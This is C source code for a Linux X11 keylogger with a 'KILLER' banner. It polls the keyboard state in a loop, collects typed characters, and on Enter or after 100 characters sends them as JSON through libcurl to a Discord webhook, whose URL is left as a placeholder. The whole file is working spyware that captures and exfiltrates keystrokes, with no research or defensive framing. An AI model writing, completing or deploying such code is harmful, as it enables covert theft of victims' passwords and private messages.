#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <X11/Xlib.h>
#include <X11/XKBlib.h>
#include <X11/keysym.h>
#include <curl/curl.h>

#define WEBHOOK_URL "YOU WEBHOOK"

void enviar_para_discord(const char *texto) {
    CURL *curl;
    CURLcode res;

    curl = curl_easy_init();
    if(curl) {
        char json_payload[2048];
        snprintf(json_payload, sizeof(json_payload), "{\"content\": \"[LOG]: %s\"}", texto);

        struct curl_slist *headers = NULL;
        headers = curl_slist_append(headers, "Content-Type: application/json");

        curl_easy_setopt(curl, CURLOPT_URL, WEBHOOK_URL);
        curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
        curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json_payload);

        res = curl_easy_perform(curl);
        
        curl_slist_free_all(headers);
        curl_easy_cleanup(curl);
    }
}



int main() {
    char log[] = 
        "\033[0;35m"
        "   __ ________   __   _______\n"
        "  / //_/  _/ /  / /  / __/ _ \\\n"
        " / ,< _/ // /__/ /__/ _// , _/\n"
        "/_/|_/___/____/____/___/_/|_|\n"
        "\033[0m";
    Display *dsp;
    char chaves_retorno[32];
    char chaves_anteriores[32] = {0};
    char buffer_texto[1000] = "";

    curl_global_init(CURL_GLOBAL_ALL);

    dsp = XOpenDisplay(NULL);
    if (dsp == NULL) {
        printf("Erro ao conectar ao X server.\n");
        return 1;
    }

    
    while (1) {
        system("clear");
        printf("%s",log);
        XQueryKeymap(dsp, chaves_retorno);

        for (int i = 0; i < 256; i++) {
            int pressionada = (chaves_retorno[i / 8] & (1 << (i % 8)));
            int estava_pressionada = (chaves_anteriores[i / 8] & (1 << (i % 8)));

            if (pressionada && !estava_pressionada) {
                KeySym sym = XkbKeycodeToKeysym(dsp, i, 0, 0);
                
                if (sym != NoSymbol) {
                    char *nome_tecla = XKeysymToString(sym);
                    
                    if (nome_tecla != NULL) {
                        if (strcmp(nome_tecla, "space") == 0) {
                            strcat(buffer_texto, " ");
                        } else if (strcmp(nome_tecla, "Return") == 0) {
                        } else if (strlen(nome_tecla) == 1) {
                            strcat(buffer_texto, nome_tecla);
                        }
                        fflush(stdout);

                        if (strcmp(nome_tecla, "Return") == 0 || strlen(buffer_texto) >= 100) {
                            if (strlen(buffer_texto) > 0) {
                                enviar_para_discord(buffer_texto);
                                buffer_texto[0] = '\0'; 
                            }
                        }
                    }
                }
            }
        }

        memcpy(chaves_anteriores, chaves_retorno, 32);

        usleep(10000);
    }

    XCloseDisplay(dsp);
    curl_global_cleanup();
    return 0;
}